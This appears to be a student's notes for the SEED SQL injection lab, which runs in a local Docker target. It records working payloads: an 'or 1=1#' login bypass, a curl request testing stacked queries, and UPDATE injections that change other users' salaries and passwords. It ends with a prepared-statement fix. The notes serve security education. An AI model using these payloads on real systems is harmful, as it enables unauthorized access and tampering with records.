# Lab 04 注入 Payload 记录

> 仅用于 SEED SQL 注入实验的本地 Docker 靶场。

## 登录绕过

```text
Username: admin' or 1=1#
Password: x
```

## `SELECT` / 多语句测试

```bash
curl -G 'http://www.seed-server.com/unsafe_home.php' \
  --data-urlencode "username=admin'; SELECT 1;#" \
  --data-urlencode "Password=x"
```

后端检查：

```bash
docker-compose exec www grep -nE 'query|multi_query' /var/www/SQL_Injection/unsafe_home.php
```

## `UPDATE` 注入

修改自己的工资：

```text
', salary=999999 WHERE name='Alice';#
```

修改 Boby 的工资：

```text
', salary=1 WHERE name='Boby';#
```

修改 Boby 的密码：

```text
', Password=SHA1('boby123') WHERE name='Boby';#
```

## 防御对照

把 `unsafe_home.php` / `unsafe_edit_backend.php` 中的字符串拼接改为参数化查询（Prepared Statement），例如：

```php
$stmt = $conn->prepare("SELECT id, name, eid, salary, birth, ssn, phoneNumber, address, email, nickname, Password FROM credential WHERE name=? AND Password=sha1(?)");
$stmt->bind_param("ss", $name, $pwd);
$stmt->execute();
```

再次提交上述 Payload，应作为普通字符串处理，不再改变 SQL 结构。
